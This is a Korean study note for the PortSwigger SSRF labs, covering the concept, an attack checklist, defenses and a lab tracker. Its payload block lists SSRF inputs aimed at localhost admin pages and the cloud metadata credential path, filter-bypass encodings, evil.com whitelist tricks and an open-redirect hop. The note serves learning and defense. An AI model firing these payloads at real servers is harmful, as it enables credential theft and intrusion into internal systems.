# 서버 측 요청 위조 (SSRF)

- 원문 주제: Server-side request forgery (SSRF)
- 공식 랩 목록: [LABS.md](../../LABS.md#ssrf)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

서버가 공격자가 지정한 URL로 **대신 요청을 보내게** 만드는 취약점. 서버는 내부망·클라우드 메타데이터·localhost에 접근할 수 있으므로, 외부에서 못 닿는 자원을 서버를 통해 공격한다.

주요 표적:

- `http://localhost/admin` 같은 내부 전용 관리 기능
- 클라우드 메타데이터 `http://169.254.169.254/` (자격 증명 탈취)
- 내부 IP 대역 스캔

응답이 안 보이면 blind SSRF로, OOB(Collaborator)로 요청 도달 여부만 확인한다.

## 공격 흐름 / 체크리스트

1. 서버가 URL/호스트를 받아 요청하는 기능을 찾는다(웹훅, 이미지 불러오기, 재고 확인 등).
2. 그 값을 내부 주소로 바꿔 응답 변화를 본다.
3. 필터가 있으면 우회한다.
   - 블랙리스트: 대체 표기(`127.1`, `0`, `[::1]`, 10진수 IP), 대소문자
   - 화이트리스트: `@`, `#`, URL 파싱 차이, 하위 도메인 트릭
   - 오픈 리다이렉트를 경유해 내부로 점프
4. 응답이 없으면 OOB로 도달만 확인(blind).

## 자주 쓰는 페이로드

```text
# 기본
http://localhost/admin
http://127.0.0.1/
http://169.254.169.254/latest/meta-data/iam/security-credentials/

# 블랙리스트 우회
http://127.1/            http://0/            http://[::1]/
http://2130706433/       (127.0.0.1의 10진수)

# 화이트리스트 우회 (신뢰 도메인이 앞에 와야 할 때)
http://trusted.com@evil.com/
http://evil.com#trusted.com/

# 오픈 리다이렉트 경유
https://trusted.com/redirect?url=http://169.254.169.254/
```

## 방어 방법

- 사용자 입력 URL을 **허용 목록**으로 제한한다(스킴·호스트·포트).
- 블랙리스트 대신 화이트리스트. 해석 후 최종 목적지를 다시 검증한다.
- 응답을 그대로 사용자에게 돌려주지 않는다.
- 내부 서비스도 인증을 요구한다(네트워크 위치만 믿지 않기).
- 메타데이터 엔드포인트 접근을 네트워크 단에서 차단한다(IMDSv2 등).

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [로컬 서버를 대상으로 한 기본 SSRF](https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-localhost) |[풀이](01-basic-ssrf-against-localhost.md) |
| ⬜ | 🟢 초급 | [다른 백엔드 시스템을 대상으로 한 기본 SSRF](https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-backend-system) |[풀이](02-basic-ssrf-against-backend-system.md) |
| ⬜ | 🟡 중급 | [OOB 탐지를 이용한 Blind SSRF](https://portswigger.net/web-security/ssrf/blind/lab-out-of-band-detection) |[풀이](03-out-of-band-detection.md) |
| ⬜ | 🟡 중급 | [블랙리스트 기반 입력 필터가 있는 SSRF](https://portswigger.net/web-security/ssrf/lab-ssrf-with-blacklist-filter) |[풀이](04-ssrf-with-blacklist-filter.md) |
| ⬜ | 🟡 중급 | [오픈 리다이렉션 취약점으로 필터를 우회하는 SSRF](https://portswigger.net/web-security/ssrf/lab-ssrf-filter-bypass-via-open-redirection) |[풀이](05-ssrf-filter-bypass-via-open-redirection.md) |
| ⬜ | 🔴 고급 | [Shellshock을 이용한 Blind SSRF](https://portswigger.net/web-security/ssrf/blind/lab-shellshock-exploitation) |[풀이](06-shellshock-exploitation.md) |
| ⬜ | 🔴 고급 | [화이트리스트 기반 입력 필터가 있는 SSRF](https://portswigger.net/web-security/ssrf/lab-ssrf-with-whitelist-filter) |[풀이](07-ssrf-with-whitelist-filter.md) |

## 참고

- [PortSwigger — SSRF](https://portswigger.net/web-security/ssrf)
- [OWASP — SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
